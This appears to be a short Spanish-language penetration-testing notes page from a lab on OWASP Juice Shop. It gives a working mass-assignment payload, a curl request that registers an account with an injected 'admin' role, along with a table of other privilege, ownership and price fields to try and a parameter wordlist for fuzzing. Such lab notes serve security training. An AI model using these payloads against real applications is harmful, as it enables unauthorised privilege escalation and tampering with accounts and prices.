# Payloads — mass-assignment

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/06-mass-assignment.md`.
> El resto de payloads de esta página no se ha ejecutado.

```bash
BASE=http://localhost:3000
curl -s "$BASE/api/Users" -H 'Content-Type: application/json' -d "$(jq -n --arg p "$PASS_A" \
  '{email:"test-ma@lab.local",password:$p,passwordRepeat:$p,role:"admin"}')" | jq '.data.role'
```
**Éxito:** `"admin"`, y el JWT del login posterior lleva ese rol. Reto: "Admin
Registration". Anota la cuenta en `creds.md`.

## Campos candidatos
| Tipo | Campos |
|---|---|
| Rol | `role`, `isAdmin`, `is_admin`, `roles[]`, `permissions` |
| Propiedad | `UserId`, `ownerId`, `accountId` |
| Estado | `verified`, `isActive`, `emailConfirmed` |
| Dinero | `price`, `balance`, `discount` |

Prueba también anidado (`{"user":{"role":"admin"}}`) y formulario (`user[role]=admin`).
Diccionario: `/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt`.
